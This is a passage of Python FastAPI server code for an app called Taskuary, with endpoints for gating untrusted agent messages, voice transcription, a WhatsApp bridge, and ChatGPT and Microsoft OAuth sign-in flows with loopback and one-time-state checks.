        if on and not name: raise rn.Miss("Reason Network didn't say who you are on it - finish its own setup first (reason-network setup).")
        g = rn.apply_gate(rn.settings(c)['trusted'], name, on)
        if on and rn.has('folder'): rn.folder(rn.assistant_folder(), True)
        return g
    g = _reason(go)
    rn.save_settings(store, c, ACTOR, gate=on)
    store.audit('connector', c['ConnectorId'], 'reason_gate', ACTOR, detail={'on': on})
    return {'gate': g}


@app.post('/api/reason/folder')
def reason_folder(payload: dict):
    "One repository's checkout (or the Assistant's folder) off the network or back on - reason-network folder <path> off|on."
    rn, c = _reason_card()
    path, off = str(payload.get('path') or ''), payload.get('off') is not False
    if path not in set(rn.checkouts(store).values()) | {rn.assistant_folder()}:
        raise HTTPException(422, "only a repository's checkout Taskuary knows, or Taskuary's own chat folder")
    said = _reason(lambda: rn.folder(path, off))
    cur = rn.settings(c)['off']
    rn.save_settings(store, c, ACTOR, off=[*cur, path] if off and path not in cur else [p for p in cur if p != path or off])
    store.audit('connector', c['ConnectorId'], 'reason_folder', ACTOR, detail={'path': path, 'off': off})
    return {'said': said}


@app.post('/api/reason/held/{mid}')
def reason_held(mid: str, payload: dict):
    "A held message from someone untrusted: delivered as it is, or dropped - the owner's word, said on its task."
    rn, c = _reason_card()
    deliver = payload.get('deliver') is True
    said = _reason(lambda: rn.settle([mid], deliver))
    store.audit('connector', c['ConnectorId'], 'reason_delivered' if deliver else 'reason_dropped', ACTOR, detail={'id': mid})
    tid = rn.state()['held'].get(mid)
    if tid and store.get_task(int(tid)):
        store.add_comment(int(tid), ACTOR, 'human', 'You delivered it to the agent it was for.' if deliver else 'You dropped it - no agent saw it.')
    return {'said': said}


@app.post('/api/tasks/{tid}/reason-ask')
def task_reason_ask(tid: int, payload: dict):
    "Ask a trusted teammate's agent about this task; the question and the reply are notes on it (reasonnet.ask)."
    if not store.get_task(tid): raise HTTPException(404, 'task not found')
    if demo.enabled(): raise HTTPException(409, 'the demo has no Reason Network')
    from . import reasonnet as rn
    return _reason(lambda: rn.ask(store, tid, str(payload.get('to') or ''), str(payload.get('text') or ''), ACTOR))


# ── Voice (taskuary/voice.py): speech to text for the funnel and for the prompt box ──
@app.get('/api/voice/status')
def voice_status(request: Request, builtin: bool = False, refresh: bool = False):
    from . import voice
    out = voice.ready(store)
    if builtin and out['ready']: out['builtin'] = voice.builtin()
    # Windows voice typing types on THIS computer's desktop: a page on another device never gets it
    if out.get('builtin') and not _is_loopback(request.client.host if request.client else ''): out['builtin'] = None
    return out

@app.post('/api/voice/keys')
def voice_keys(request: Request):
    """The mic's press in a page on this computer: Win+H, so Windows voice typing opens on the box the page just focused - or closes."""
    from . import voice
    if not voice.builtin() or not _is_loopback(request.client.host if request.client else ''):
        raise HTTPException(409, "Windows voice typing works only in Taskuary on the Windows computer it runs on - set up a voice AI to dictate here")
    try: voice.toggle_voice_typing()
    except (RuntimeError, OSError) as e: raise HTTPException(409, str(e))
    return {'toggled': True}

# THE FIX IS A BUTTON (the owner, 2026-11-09: "just request the permission like a normal app and they can hit approve"): a mic that
# Windows' privacy settings keep from hearing opens the very page, on this computer only - a page on another device has no Windows here
_SETTINGS = {'speech': 'ms-settings:privacy-speech', 'microphone': 'ms-settings:privacy-microphone'}

@app.post('/api/voice/open-settings')
def voice_open_settings(request: Request, which: str = 'speech'):
    if which not in _SETTINGS: raise HTTPException(422, 'speech or microphone')
    if sys.platform != 'win32' or not _is_loopback(request.client.host if request.client else ''):
        raise HTTPException(409, "Windows' settings open only on the computer Taskuary runs on")
    from . import spawn
    try: spawn.bare(['explorer.exe', _SETTINGS[which]], outlive=True)     # the owner's Settings; explorer opens an ms-settings: page; every process goes through spawn
    except OSError as e: raise HTTPException(409, f'Windows would not open its settings: {str(e)[:120]}')
    store.audit('setting', 0, 'voice_open_settings', ACTOR, detail={'which': which})
    return {'opened': which}

@app.get('/api/voice/vocabulary')
def voice_vocabulary():
    from . import voice
    return {'terms': voice.vocabulary(store), 'limit': voice.VOCAB_MAX}

@app.put('/api/voice/vocabulary')
def voice_vocabulary_save(body: dict):
    from . import voice
    try: terms = voice.save_vocabulary(store, body.get('terms'), ACTOR)
    except ValueError as e: raise HTTPException(422, str(e))
    store.audit('setting', 0, 'voice_vocabulary', ACTOR, detail={'count': len(terms)})
    return {'terms': terms, 'limit': voice.VOCAB_MAX}

_VOICE_POOL = None      # the mic's own threads: a dictation never queues behind the shared pool's model calls and polls

@app.post('/api/voice/transcribe')
async def voice_transcribe(request: Request):
    """A clip from the browser's microphone, posted as the raw body (no multipart dependency):
    the text comes back and goes wherever the prompt box goes."""
    global _VOICE_POOL
    from concurrent.futures import ThreadPoolExecutor
    from functools import partial
    from . import voice
    t0 = time.time()
    data = await request.body()
    logger.info(f'voice: {len(data) // 1024} KB clip arrived in {time.time() - t0:.1f}s')
    if not data: raise HTTPException(422, 'no audio in the request')
    mime = (request.headers.get('content-type') or 'audio/webm').split(';')[0].strip()
    # a call to the transcription service, seconds long: on the loop it froze every pane and request until it answered
    def num(h):
        try: return float(request.headers.get(h))
        except (TypeError, ValueError): return None
    # the browser's measure of its own recording (MicButton): a silent clip is answered "nothing heard", never sent to be made up
    _VOICE_POOL = _VOICE_POOL or ThreadPoolExecutor(4, thread_name_prefix='voice')
    try: return await asyncio.get_running_loop().run_in_executor(_VOICE_POOL, partial(
        voice.transcribe, store, data, mime, f'clip.{voice.ext_for(mime)}', mic=True, level=num('x-voice-level'), seconds=num('x-voice-seconds')))
    except RuntimeError as e: raise HTTPException(409, str(e))
    except requests.RequestException as e: raise HTTPException(502, f'could not reach the transcription service: {str(e)[:160]}')

@app.post('/api/messages/{mid}/transcribe')
def message_transcribe(mid: int):
    """A voice note that landed untranscribed (no connector at the time): the audio is attached,
    so it is transcribed now and the body replaced."""
    from . import voice
    try: out = voice.transcribe_message(store, mid)
    except RuntimeError as e: raise HTTPException(409, str(e))
    store.audit('message', mid, 'transcribed', ACTOR, detail={'provider': out['provider']})
    return out

@app.get('/api/connectors/{cid}/mail/folders')
def mail_folder_list(cid: int, mailbox: str):
    """A mailbox's folders, for the Mailboxes step: which ones this source reads (Inbox by default)."""
    from .channels import graph_token, mail_folders
    c = store.get_connector(cid, with_secret=True)
    if not c or c['Type'] != 'outlook': raise HTTPException(404, 'folders are an Outlook card thing')
    try:
        tok = graph_token({**json.loads(c.get('ConfigJson') or '{}'), '_cid': cid}, c.get('Secret'))
        return {'data': mail_folders(tok, mailbox)}
    except requests.HTTPError as e: raise HTTPException(502, f'Graph refused the folder list: {str(e)[:160]}')
    except RuntimeError as e: raise HTTPException(409, str(e))

@app.get('/api/connectors/{cid}/wa/status')
def wa_status(cid: int):
    """Paired or not - the pairing QR as an SVG for the card to draw (messengers.wa_status), and
    what Taskuary's own bridge manager is doing (installing, starting, running, failed)."""
    from .messengers import wa_status as _status
    from . import wabridge
    c = store.get_connector(cid, with_secret=True)
    if not c or c['Type'] != 'whatsapp': raise HTTPException(404, 'not a WhatsApp connector')
    # node: the one thing the card cannot install for the owner - step 1 of the pairing box turns on it
    try: return {**_status(c), 'bridge': True, 'node': True, 'manager': wabridge.state()}
    except RuntimeError as e: return {'connected': False, 'bridge': False, 'node': bool(wabridge.node()), 'detail': str(e), 'manager': wabridge.state()}   # bridge down is a state, not a 500

@app.post('/api/connectors/{cid}/wa/bridge/start')
def wa_bridge_start(cid: int, force_install: bool = False):
    """Install the bridge's dependency if needed and start it detached - the card's button and the
    setup agent's verb, instead of a shell command that never returns (wabridge.py)."""
    from . import wabridge
    c = store.get_connector(cid)
    if not c or c['Type'] != 'whatsapp': raise HTTPException(404, 'not a WhatsApp connector')
    store.audit('connector', cid, 'wa_bridge_start', ACTOR)
    # a computer without Node gets Taskuary's own portable one here, downloaded in the background (#278, noderuntime.py)
    return wabridge.start(force_install, filter_policy=wabridge.filter_policy(store, cid), fetch_node=True)

@app.post('/api/connectors/{cid}/wa/bridge/stop')
def wa_bridge_stop(cid: int):
    from . import wabridge
    return wabridge.stop(hold=True)              # stopped on purpose: the supervisor does not start it again

@app.post('/api/connectors/{cid}/wa/bridge/restart')
def wa_bridge_restart(cid: int):
    """Stop the running bridge (ours or one started by hand - found by its port) and start the one on
    disk: how a paired bridge picks up newer bridge code without the owner touching a shell."""
    from . import wabridge
    c = store.get_connector(cid)
    if not c or c['Type'] != 'whatsapp': raise HTTPException(404, 'not a WhatsApp connector')
    store.audit('connector', cid, 'wa_bridge_restart', ACTOR)
    return wabridge.restart(filter_policy=wabridge.filter_policy(store, cid), fetch_node=True)

@app.post('/api/connectors/{cid}/wa/bridge/pair-again')
def wa_bridge_pair_again(cid: int):
    """Unlink this device, set its pairing aside and start the bridge unpaired - the card then shows the QR (wabridge.pair_again).
    The card's button when the bridge is logged out, or when the contact-name sync keeps failing for a missing key."""
    from . import wabridge
    c = store.get_connector(cid)
    if not c or c['Type'] != 'whatsapp': raise HTTPException(404, 'not a WhatsApp connector')
    store.audit('connector', cid, 'wa_bridge_pair_again', ACTOR)
    return wabridge.pair_again(filter_policy=wabridge.filter_policy(store, cid))

@app.get('/api/connectors/{cid}/wa/chats')
def wa_chats(cid: int):
    """Chats reachable through the paired WhatsApp account, for compose and inbound sources."""
    from .messengers import wa_chats as _chats, BridgeDown
    c = store.get_connector(cid, with_secret=True)
    if not c or c['Type'] != 'whatsapp': raise HTTPException(404, 'not a WhatsApp connector')
    from . import remote_assistant, wabridge
    # DOWN IS A STATE, NOT AN ERROR (#278): a 409 with "the WhatsApp bridge is not running at http://127.0.0.1:8977" was every page's
    # last error, and the Assistant's bug report filed it. The list is empty and says, in one line, what to press
    try: rows = _chats(c, store, kept=True)
    except BridgeDown: return {'data': [], 'down': True, 'detail': wabridge.down_line(c)}
    except RuntimeError as e: raise HTTPException(409, str(e))
    # The owner's own "Message yourself" thread wears a legacy GROUP jid, and so does every group
    # they created - the shape and the number prefix cannot tell those apart, so the count of people
    # in the room does (remote_assistant.own_thread).
    guide = remote_assistant.chat_of(c)
    for r in rows: r['self'] = bool(r.get('group')) and remote_assistant.own_thread(store, c, r, guide)
    return {'data': rows}

# ── SET UP WITH AI, every kind, on its own page (taskuary/build.py): the Assistant drafts, checks, saves; the page shows its steps ──
class BuildBody(BaseModel): kind: str; words: str = ''; message_id: int | None = None
class BuildAnswer(BaseModel): text: str

@app.post('/api/build')
def build_start(body: BuildBody):
    from . import build
    m = store.get_message(body.message_id) if body.message_id is not None else None
    # ...a past email a skill is made from: reference data, read by the model as such (build.SKILL_SYSTEM)
    example = {k: m.get(k) for k in ('Subject', 'FromName', 'SentAt')} | {'BodyText': (m.get('BodyText') or '')[:12000]} if m else None
    try: return build.start(store, body.kind, body.words, example)
    except ValueError as e: raise HTTPException(422, str(e))

@app.get('/api/build/{bid}')
def build_view(bid: str):
    from . import build
    v = build.view(bid)
    if v is None: raise HTTPException(404, 'that setup is over - press Set up with AI to start again')
    return v

@app.post('/api/build/{bid}/answer')
def build_answer(bid: str, body: BuildAnswer):
    from . import build
    try: return build.answer(store, bid, body.text)
    except KeyError: raise HTTPException(404, 'that setup is over - press Set up with AI to start again')
    except ValueError as e: raise HTTPException(422, str(e))

# ── Sign in with ChatGPT (taskuary/chatgptauth.py): the owner's ChatGPT plan as a brain, no API key ──
def _chatgpt_card(cid):
    c = store.get_connector(cid)
    if not c or c['Type'] != 'chatgpt': raise HTTPException(404, 'Sign in with ChatGPT lives on the ChatGPT card')
    return c, json.loads(c.get('ConfigJson') or '{}')

@app.post('/api/connectors/{cid}/chatgpt/signin')
def chatgpt_signin(cid: int):
    """Start the browser sign-in: the URL the page opens, and a flow id to poll with. The browser comes back to a
    listener on 127.0.0.1 that lives only for this attempt."""
    from . import chatgptauth, firstrun
    _c, cfg = _chatgpt_card(cid)
    store.set_setting(firstrun.FIX, '', ACTOR)                  # a new attempt: the last pick's failure is not this one's
    try: return chatgptauth.start(cfg)
    except RuntimeError as e: raise HTTPException(409, str(e))

@app.post('/api/connectors/{cid}/chatgpt/poll')
def chatgpt_poll(cid: int, body: dict):
    """pending until the browser comes back; then the card is signed in as them - the refresh token is its secret, the
    issued client id and this install's host id its config."""
    from . import chatgptauth, firstrun
    _c, cfg = _chatgpt_card(cid)
    # A SIGN-IN THAT FAILED IS SAID ON ITS CARD, and anything that goes wrong ends it (the owner, 2026-10-20: the sign-in failed,
    # the card still said "finish signing in", and closed and opened again it read "Not set up" as if nothing had happened): the
    # failure is the card's LastError - its red dot and its words - until a sign-in works
    # ...and setup's own fix, like a key or a CLI that failed (firstrun.FIX): a failure on another card stood alone over this one,
    # and the ChatGPT card just pressed was nowhere on the screen
    def failed(why):
        said = f"The ChatGPT sign-in didn't finish: {why}"
        store.touch_connector(cid, said)
        store.set_setting(firstrun.FIX, json.dumps({'key': f'c{cid}', 'name': 'chatgpt', 'title': 'ChatGPT', 'fix': '', 'setup': '', 'install': '',
                                                    'why': f'{said.rstrip(".")}. Pick ChatGPT to try again, or pick another AI.', 'detail': ''}), ACTOR)
        return {'status': 'error', 'detail': why}
    try: t = chatgptauth.poll((body or {}).get('flow') or '')
    except RuntimeError as e: return failed(str(e))
    except requests.RequestException as e: return failed(f'could not reach auth.openai.com: {str(e)[:160]}')
    # ...a 500 here (an answer that was not JSON) left the page polling over a sign-in that was already over
    except Exception as e:
        logger.warning(f'chatgpt sign-in poll failed: {e!r}')
        return failed(f'the answer from OpenAI could not be read ({type(e).__name__})')
    if t.get('pending'): return {'status': 'pending'}
    # the sign-in's own keys merged over the card as it is NOW: the copy read before OpenAI answered is not written back (merge_config)
    signed = {'auth': 'user', 'client_id': t['client_id'], 'host_id': t['host_id'], 'account': t['email'], 'name': t['name'],
              'sub': t['sub'], 'granted_scope': t['scope']}
    cfg = {**cfg, **signed}
    store.save_connector({'ConnectorId': cid, 'Secret': t['refresh_token'], 'Active': 1}, ACTOR)
    store.merge_connector_config(cid, signed)
    store.audit('connector', cid, 'chatgpt_signin', ACTOR, detail={'account': t['email']})
    store.touch_connector(cid)                                  # the last failure is over
    # ...and with no brain chosen, the one just signed in IS the brain, now - "Pick it as a brain under Settings" sent a
    # first-time owner off to a page they had never seen, and the mail sat untriaged meanwhile (a first-run log, 2026-10-14)
    # ...and it does nothing by itself (the owner, 2026-12-04: "connectors don't automatically do anything. you should have to turn it on for
    # that"): signed in, it sorts nothing until he picks it under Settings
    return {'status': 'ok', 'account': t['email'], 'name': t['name'], 'adopted': False}

@app.post('/api/connectors/{cid}/chatgpt/cancel')
def chatgpt_cancel(cid: int, body: dict):
    """Cancel on the card. Stopping only the page left the listener up: a sign-in finished in the open tab showed
    success in the browser, and the app never collected it."""
    from . import chatgptauth
    _chatgpt_card(cid)
    chatgptauth.cancel((body or {}).get('flow') or '')
    return {'ok': True}

@app.post('/api/connectors/{cid}/chatgpt/signout')
def chatgpt_signout(cid: int):
    """End the session at OpenAI and forget it here. The host id stays: this install is the same host next time."""
    from . import chatgptauth
    c, cfg = _chatgpt_card(cid)
    keep = {k: v for k, v in cfg.items() if k in ('host_id', 'model')}
    # signed out here at once; the session is ended at OpenAI once the page's Undo has passed (recentlydeleted.purge) - a
    # revoked session could never be undone
    from . import recentlydeleted
    out = recentlydeleted.sign_out(store, cid, c.get('Name') or 'ChatGPT', keep, revoke='chatgpt', cfg_before=cfg)
    store.audit('connector', cid, 'chatgpt_signout', ACTOR)
    return {'ok': True, **out}

# ── Sign in with Microsoft (taskuary/msauth.py): Graph for a regular user, through the company's own app ──
_MSFLOWS = {}   # flow id -> a sign-in in progress (a device code being polled, or a browser round awaiting its callback); minutes, then gone
MS_TTL = 600    # a browser round not back in ten minutes is over: its state answers nothing after that

class MsSignInBody(BaseModel):
    acropora: bool = False
    files: bool | None = None        # Allow saving files: this sign-in asks for Files.ReadWrite too (None: as the card already says)
    code: bool = False               # the fallback the owner picks: a device code, for a Taskuary the browser cannot reach on localhost
    client_id: str | None = None     # the company's own app, as typed on the card: kept on the card from this press on
    tenant_id: str | None = None


@app.post('/api/connectors/{cid}/ms/signin')
def ms_signin(cid: int, body: MsSignInBody | None = None):
    """Start a Microsoft sign-in and return a flow id to poll with. By default the browser one: the authorize URL to open, which comes
    back to /api/ms/callback on this machine (msauth.browser_start - PKCE, a one-time state). `code`: the device-code fallback - the
    code and URL to show. `files` turns the card's "Allow saving files" on or off - the scopes asked for follow it, and the card keeps
    the choice once the sign-in completes (_ms_finish)."""
    import secrets as _secrets
    from . import msauth
    c = _ms_card(cid)
    cfg_ = json.loads(c.get('ConfigJson') or '{}')
    body = body or MsSignInBody()
    if body.files is not None: cfg_['allow_files'] = bool(body.files)
    # THE COMPANY'S OWN APP (msauth.py): the ids typed on the card ride the press, and the card keeps them whatever the sign-in
    # answers - a refusal names what to fix in that app, and the next press starts from what was typed
    typed = {k: str(getattr(body, k) or '').strip() for k in ('client_id', 'tenant_id')}
    if body.acropora:
        # Keep the previous app and its token paired on cancellation or refusal. _ms_finish
        # persists the selected registration only after the account has been checked.
        cfg_.update(msauth.acropora_app(c['Type']))
    elif any(typed.values()):
        why = msauth.check_app(typed['client_id'] or cfg_.get('client_id'), typed['tenant_id'])
        if why: raise HTTPException(409, why[0].upper() + why[1:])
        if not typed['client_id']: typed.pop('client_id')
        cfg_.update(typed)
        if not c.get('HasSecret'):
            store.merge_connector_config(cid, typed)            # the typed ids alone, over the card as it is after the app check
    # ...a Teams card with no app of its own signs in through the Outlook card's (the same company registration; its ids are not copied onto
    # the Teams card, so changing the Outlook card's app moves both)
    if c['Type'] == 'teams' and not str(cfg_.get('client_id') or '').strip():
        for o in store.list_connectors():
            k = json.loads(o.get('ConfigJson') or '{}') if o.get('Type') == 'outlook' else {}
            if k.get('client_id') == msauth.ACROPORA_CLIENT_ID: continue
            if str(k.get('client_id') or '').strip():
                cfg_ = {**cfg_, 'client_id': k['client_id'], **({'tenant_id': k['tenant_id']} if k.get('tenant_id') else {})}; break
    # a tenant that refused the people scopes once is not asked for them on every sign-in (_ms_retry_base)
    scope = msauth.scopes_for(c['Type'], bool(cfg_.get('allow_files')), people=not cfg_.get('people_refused'))
    for k, v in list(_MSFLOWS.items()):
        if time.time() - v.get('at', 0) > 1800: _MSFLOWS.pop(k, None)
    # `was`: the card as read here - what the sign-in itself changes (the files choice, a refused scope) is told from it at the finish
    flow, f = _secrets.token_urlsafe(12), {'cid': cid, 'kind': c['Type'], 'cfg': cfg_, 'at': time.time(), 'was': json.loads(c.get('ConfigJson') or '{}')}
    if not body.code:
        redirect = msauth.redirect_uri(cfg['server'].get('port'))
        try: b = msauth.browser_start(cfg_, scope, redirect)
        except RuntimeError as e: raise HTTPException(409, str(e))
        _MSFLOWS[flow] = {**f, 'state': b['state'], 'verifier': b['verifier'], 'redirect': redirect, 'scope': scope, 'done': None}
        return {'flow': flow, 'mode': 'browser', 'url': b['url'], 'expires_in': MS_TTL}
    try: d = msauth.device_start(cfg_, scope)
    except RuntimeError as e: raise HTTPException(409, str(e))
    except requests.RequestException as e: raise HTTPException(502, f'could not reach login.microsoftonline.com: {str(e)[:160]}')
    if d.pop('tenant', None): _ms_consumers(cid, f)        # an app for personal accounts only: this round and the card move to /consumers
    _MSFLOWS[flow] = {**f, 'device_code': d.pop('device_code'), 'scope': scope}
    return {'flow': flow, 'mode': 'code', **d}

def _ms_retry_base(f):
    """An admin-approval refusal of a round that asked for the optional people scopes: the base scopes alone, which the admin may well
    have approved (a tenant consented before the people search existed, user consent off). The round remembers the refusal, and the
    card keeps it once the sign-in completes (_ms_finish); its people-search caption says why contacts are not searched. None: the
    round asked for nothing optional, so the refusal is the tenant's answer and stands."""
    from . import msauth
    if not msauth.has_optional(f.get('scope') or ''): return None
    f['cfg']['people_refused'] = True
    return msauth.scopes_for(f.get('kind'), bool(f['cfg'].get('allow_files')), people=False)

def _ms_consumers(cid, f):
    """Microsoft said the app takes personal accounts only (msauth.personal_door): the round asks /consumers from here on, and so
    does the card - unless the round runs on the Outlook card's borrowed app, whose own card learns it when it signs in."""
    f['cfg']['tenant_id'] = 'consumers'
    if str(json.loads((store.get_connector(cid) or {}).get('ConfigJson') or '{}').get('client_id') or '').strip():
        store.merge_connector_config(cid, {'tenant_id': 'consumers'})

def _reads(cid):
    c = store.get_connector(cid) if cid else None
    return bool(c and c.get('Active') and c.get('HasSecret'))

# ── personal Teams (Teams free): signed in once in the card's own browser view, read through it (teamsweb.py) ──
@app.post('/api/connectors/{cid}/teamsweb/signin')
def teamsweb_signin(cid: int):
    """Open the card's browser on Teams for the owner to sign in - its {sid} is what the card's browser view watches. Taskuary keeps
    nothing of the sign-in; the browser keeps its cookies (browserview.start restores and closes them)."""
    from . import browserview, teamsweb
    c = _ms_card(cid)
    if not teamsweb.personal(c): raise HTTPException(409, 'this Teams card is set to a work or school account')
    if browserview.can_set_up(): raise HTTPException(409, (why := browserview.set_up_soon()) and f'The browser could not be set up on this computer: {why}' or browserview.COMING)
    if not browserview.installed(): raise HTTPException(409, teamsweb.NO_BROWSER)
    sid = teamsweb.sid_of(cid)
    if not browserview.start(sid, teamsweb.HOME): raise HTTPException(503, 'the browser did not start - press Sign in again')
    return {'sid': sid}

@app.post('/api/connectors/{cid}/teamsweb/done')
def teamsweb_done(cid: int):
    """The owner says they signed in: the browser is closed so its cookies are written (agent-browser saves them on close, never on
    a clock - browserview.AUTOSAVE_MS), then the card's Test reads the page once through a fresh one."""
    from . import browserview, teamsweb
    from .channels import test_connector
    c = _ms_card(cid)
    if not teamsweb.personal(c): raise HTTPException(409, 'this Teams card is set to a work or school account')
    browserview.close(teamsweb.sid_of(cid))
    return test_connector(store, cid)

def _ms_card(cid):
    """Outlook and Teams both sign in with Microsoft, each card its own account (a Teams card asks for chat scopes)."""
    c = store.get_connector(cid)
    if not c or c['Type'] not in ('outlook', 'teams'): raise HTTPException(404, 'Sign in with Microsoft lives on the Outlook and Teams cards')
    return c

def _ms_admin(f):
    from . import msauth
    return msauth.admin_consent_url(f['cfg'], msauth.scopes_for(f.get('kind'), bool(f['cfg'].get('allow_files'))))

@app.post('/api/connectors/{cid}/ms/poll')
def ms_poll(cid: int, body: dict):
    """One poll of a sign-in. pending until the user finishes in the browser; then the card is
    connected as them: refresh token saved as the secret, their mailbox added as the source."""
    from . import msauth
    flow = (body or {}).get('flow')
    f = _MSFLOWS.get(flow)
    if not f or f['cid'] != cid: raise HTTPException(404, 'no such sign-in in progress - start it again')
    if 'verifier' in f:                  # a browser round: the callback did the work, this only reports it
        if f.get('done'): _MSFLOWS.pop(flow, None); return f['done']
        if time.time() - f['at'] > MS_TTL:
            _MSFLOWS.pop(flow, None)
            return {'status': 'error', 'detail': 'the sign-in was not finished in ten minutes - press Sign in with Microsoft to start again'}
        return {'status': 'pending'}
    try: t = msauth.device_poll(f['cfg'], f['device_code'])
    except msauth.AdminConsent as e:
        base = _ms_retry_base(f)
        if base:                         # a fresh code for the base scopes: the card shows it in place of the old one
            try: d = msauth.device_start(f['cfg'], base)
            except (RuntimeError, requests.RequestException) as e2:
                _MSFLOWS.pop(flow, None); return {'status': 'error', 'detail': str(e2)[:300]}
            f.update(device_code=d.pop('device_code'), scope=base, at=time.time())
            return {'status': 'pending', 'restart': {'mode': 'code', **d}}
        _MSFLOWS.pop(flow, None)
        return {'status': 'error', 'detail': str(e), 'admin_consent_url': _ms_admin(f)}
    except msauth.CompanyPolicy as e:
        _MSFLOWS.pop(flow, None)
        return {'status': 'error', 'detail': str(e), 'admin_consent_url': _ms_admin(f)}
    except RuntimeError as e:
        _MSFLOWS.pop(flow, None)
        return {'status': 'error', 'detail': str(e)}
    if t.get('pending'): return {'status': 'pending'}
    _MSFLOWS.pop(flow, None)
    return _ms_finish(cid, f, t)

@app.post('/api/connectors/{cid}/ms/cancel')
def ms_cancel(cid: int, body: dict):
    """The card's Cancel: the round is forgotten, so its state answers nothing if the browser tab is finished after all."""
    f = _MSFLOWS.get((body or {}).get('flow'))
    if f and f['cid'] == cid: _MSFLOWS.pop(body['flow'], None)
    return {'ok': True}

def _is_loopback(host) -> bool:
    import ipaddress
    try: return (a := ipaddress.ip_address(str(host or '').split('%')[0])).is_loopback or bool(getattr(a, 'ipv4_mapped', None) and a.ipv4_mapped.is_loopback)
    except ValueError: return str(host or '').lower() == 'localhost'

@app.api_route('/relay/card-{cid}/{path:path}', methods=['GET', 'POST'], include_in_schema=False)
async def card_relay(cid: int, path: str, request: Request):
    """An AI card's harness CLI asks its model HERE (relay.py): the request goes on to the card's own endpoint with its body masked, and the
    answer comes back as it arrives. This computer only, and only the caller holding that card's relay token - no page, no other process."""
    from . import relay
    if not relay.here(request.client.host if request.client else '', (request.scope.get('server') or ('',))[0]) or not relay.signed(cfg['server'], cid, request.headers):
        logger.warning(f'relay: refused {request.method} card {cid} from {request.client.host if request.client else "nowhere"}')
        return JSONResponse({'error': {'message': "This address answers only an AI card's own agent, on this computer.", 'type': 'taskuary_relay'}}, status_code=403)
    status, headers, body = await relay.ask(store, cid, request.method, path, request.url.query, request.headers, await request.body())
    return StreamingResponse(body, status_code=status, headers=headers)

@app.get('/api/ms/callback', response_class=HTMLResponse)
def ms_callback(request: Request, code: str = None, state: str = '', error: str = None, error_description: str = None,
                admin_consent: str = None):
    """Microsoft sends the browser back here with the code. Outside the token gate like every OAuth return: it answers only a state
    ms_signin issued and nobody has used, within MS_TTL, from this machine; the code is redeemed with the round's own PKCE verifier,
    and the tab is told only whether it worked - never a token (escaped, under a CSP, no-store)."""
    import hmac
    from . import msauth
    # AN ADMIN'S APPROVAL comes back here too (msauth.admin_consent_url): ADMIN_STATE with a code, or an error - admin_consent=True from a
    # link made before it. The code is never redeemed and nobody is signed in as the admin: it starts no round, so it is answered
    # first, from any browser, as the plain page an admin who may never run Taskuary reads
    if admin_consent is not None or state == msauth.ADMIN_STATE:
        ok, head, line = msauth.admin_return(admin_consent, error, error_description or '', code)
        return _oauth_tab(ok, line, head=head, tail='')
    if not _is_loopback(request.client.host if request.client else ''):
        return _oauth_tab(False, 'This sign-in only finishes on the computer Taskuary runs on.')
    f = next((v for v in list(_MSFLOWS.values()) if v.get('state') and hmac.compare_digest(str(v['state']), str(state or ''))), None)
    if not f or f.get('claimed') or time.time() - f['at'] > MS_TTL:
        return _oauth_tab(False, 'This sign-in was not started here, was already used, or is too old - press Sign in with Microsoft on the card again.')
    f['claimed'] = True                  # a state answers once, whatever happens next
    # an app for personal accounts only, asked through /common (AADSTS9002331): the same round again through /consumers, in this tab
    if error and msauth.personal_door(f['cfg'], error_description or ''):
        _ms_consumers(f['cid'], f)
        b = msauth.browser_start(f['cfg'], f['scope'], f['redirect'])
        f.update(state=b['state'], verifier=b['verifier'], at=time.time(), claimed=False)
        from fastapi.responses import RedirectResponse
        return RedirectResponse(b['url'], status_code=302)
    try:
        if error: raise msauth.callback_error(error, error_description or '')
        if not code: raise RuntimeError('Microsoft sent no code back')
        t = msauth.code_redeem(f['cfg'], code, f['verifier'], f['redirect'], f['scope'])
        f['done'] = _ms_finish(f['cid'], f, t)
    except msauth.AdminConsent as e:
        base = _ms_retry_base(f)
        if base:                         # the same round, a new state + PKCE, base scopes: the user just signs in again in this tab
            try: b = msauth.browser_start(f['cfg'], base, f['redirect'])
            except RuntimeError as e2: b, f['done'] = None, {'status': 'error', 'detail': str(e2)[:300]}
            if b:
                f.update(state=b['state'], verifier=b['verifier'], scope=base, at=time.time(), claimed=False)
                from fastapi.responses import RedirectResponse
                return RedirectResponse(b['url'], status_code=302)
        else: f['done'] = {'status': 'error', 'detail': str(e), 'admin_consent_url': _ms_admin(f)}
    # ...a company policy (AADSTS50105 / 53003) is the same IT admin's to lift: the same plain line and link, never a retry
    except msauth.CompanyPolicy as e: f['done'] = {'status': 'error', 'detail': str(e), 'admin_consent_url': _ms_admin(f)}
    except (RuntimeError, requests.RequestException) as e: f['done'] = {'status': 'error', 'detail': str(e)[:300]}
    d = f['done']
    if d.get('status') == 'ok':
        return _oauth_tab(True, f"Signed in as {d.get('account') or 'your Microsoft account'}. Taskuary has it from here.",
                          head='Signed in - you can close this tab')
    # the link is drawn on the card, not in this tab: "below" there, "on the card" here
    return _oauth_tab(False, (d.get('detail') or 'the sign-in did not complete').replace('the approval link below',"the approval link on Taskuary's Outlook or Teams card"))

def _ms_finish(cid, f, t) -> dict:
    """Tokens in hand, by either road: the card is connected as the account that signed in."""
    from . import msauth
    if not t.get('refresh_token'):
        return {'status': 'error', 'detail': 'Microsoft returned no refresh token - the offline_access scope was not granted'}
    who = msauth.me(t['access_token'])
    # THE SAME ACCOUNT ON A SECOND CARD is two pollers on one mailbox: the card that already reads it says so, and this one
    # stays as it was - "Add another" is for another account, and the sign-in page picks whichever one the browser has open.
    # Asked of cards of ONE kind: the same account on an Outlook and a Teams card is one mailbox and one set of chats
    kind = f.get('kind') or 'outlook'
    other = next((x for x in store.connectors_by_type(kind) if x['ConnectorId'] != cid and x.get('Active') and x.get('HasSecret')
                  and str(json.loads(x.get('ConfigJson') or '{}').get('account') or '').lower() == (who['account'] or '').lower()),
                 None) if who['account'] else None
    if other:
        return {'status': 'error', 'detail': f"{who['account']} is already signed in on the {other['Name']} card - sign in here "
                                             "with a different Microsoft account (choose Use another account on Microsoft's page)"}
    # the sign-in's own keys - and what the round itself changed (the files choice, a refused scope) - merged over the card as it is
    # NOW: f['cfg'] is the card as it was when the sign-in STARTED, minutes ago, and writing it back undid every field saved since
    was = f.get('was') or {}
    signed = {**{k: v for k, v in f['cfg'].items() if was.get(k) != v}, 'auth': 'user', 'account': who['account'],
              'name': who['name'], **({'granted_scope': t['scope']} if t.get('scope') else {}),      # what was granted, for the send probe (PW-143)
              # ...and how and when, for the card's one line on whose permission this is (msaccess.access)
